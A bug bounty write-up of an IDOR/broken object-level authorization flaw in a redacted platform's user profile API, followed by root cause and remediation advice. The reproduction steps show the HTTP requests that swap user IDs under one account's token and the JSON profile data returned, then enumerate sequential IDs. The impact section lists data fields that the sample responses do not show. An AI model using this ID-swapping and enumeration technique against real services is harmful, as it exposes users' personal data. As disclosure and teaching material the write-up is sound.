

# Case Study: Insecure Direct Object Reference (IDOR) on User Profile API Endpoint

## Overview
- **Vulnerability Type:** Insecure Direct Object Reference (IDOR) / Broken Object Level Authorization (BOLA)
- **Target:** Enterprise Cloud Storage Platform (Redacted)
- **Endpoint:** `GET /api/v1/users/profile/{USER_ID}` *(path sanitized)*
- **Status:** Closed as Duplicate (Confirmed valid issue reported prior to submission)
- **Impact:** Unauthorized PII Disclosure & Sequential User Enumeration

---

## Summary
An Insecure Direct Object Reference (IDOR) vulnerability was identified in the user profile API endpoint of a target web application. While the endpoint enforced authentication, it failed to validate object-level authorization—allowing any authenticated user to retrieve profile information belonging to other users by modifying the numeric `{USER_ID}` path parameter. Because user identifiers were generated sequentially, an attacker could systematically enumerate user profiles across the platform.

---

## Technical Analysis & Reproduction Steps

1. **Traffic Interception**
   Authenticated requests made when loading user profile views were intercepted using Burp Suite Proxy, revealing a `GET` request containing a numeric user identifier in the URL path:

   **Request (Account A - Attacker):**
   ```http
   GET /api/v1/users/profile/10000001 HTTP/2
   Host: app.redacted-target.com
   Authorization: Bearer <account_A_token>



**Response (`200 OK`):**

```json
{
  "id": "10000001",
  "name": "Test User A",
  "companyName": "Redacted Corp",
  "jobTitle": "Security Researcher",
  "login": "user_a@example.com",
  "email": "user_a@example.com"
}

```

2. **Parameter Manipulation (Authorization Bypass)**
The request was forwarded to Burp Repeater, and the `{USER_ID}` path parameter was replaced with the identifier of a second controlled test account (`10000002`):
**Modified Request (Targeting Account B):**
```http
GET /api/v1/users/profile/10000002 HTTP/2
Host: app.redacted-target.com
Authorization: Bearer <account_A_token>

```


**Response (`200 OK`):**
```json
{
  "id": "10000002",
  "name": "Test User B",
  "companyName": "Example Org",
  "jobTitle": "Analyst",
  "login": "user_b@example.com",
  "email": "user_b@example.com"
}

```


3. **Enumeration Verification**
Decrementing and incrementing adjacent numeric IDs (e.g., `10000000`, `9999999`) consistently returned `200 OK` responses containing distinct user profile records without triggering authorization errors or rate limits.

---

## Root Cause

The backend controller validated that the incoming request carried an active authentication session, but queried the user profile table directly using the client-supplied `{USER_ID}` path parameter without verifying ownership or permissions. Specifically, the server did not check whether:

1. The requested `{USER_ID}` matched the authenticated user's session ID, or
2. The authenticated account held administrative privileges required to view cross-user profile records.

---

## Impact

* **Unauthorized PII Exposure:** Any authenticated user could access personal and organizational metadata—including full names, email addresses, phone numbers, job titles, departments, and profile avatars—belonging to other users.
* **Large-Scale User Enumeration:** Predictable, sequential numeric IDs combined with the lack of rate limiting enabled automated scraping of user directories.
* **Downstream Social Engineering Risk:** Exposed employee roles, departments, and contact details could facilitate targeted phishing or pretexting campaigns.

---

## Recommended Remediation

1. **Enforce Object-Level Authorization:** Verify on the server side that the authenticated session's user ID owns the requested `{USER_ID}` resource (or holds explicit RBAC permissions) before returning profile data, returning `403 Forbidden` otherwise.
2. **Use Context-Bound Endpoints:** Expose self-profile endpoints via session context (e.g., `/profile/me`) rather than accepting arbitrary user IDs in client requests.
3. **Adopt Non-Sequential Identifiers:** Replace sequential numeric IDs with cryptographically random UUIDv4 values to mitigate predictable enumeration.
4. **Apply Rate Limiting & Monitoring:** Enforce per-user rate limits and anomaly alerts on profile lookup endpoints to detect sequential scraping attempts.

---

## Disclaimer

*All testing was conducted responsibly within a bug bounty program using researcher-owned test accounts. No unauthorized user data was stored, modified, or exfiltrated. Target identifiers, internal API paths, and real user IDs have been sanitized for responsible disclosure.*

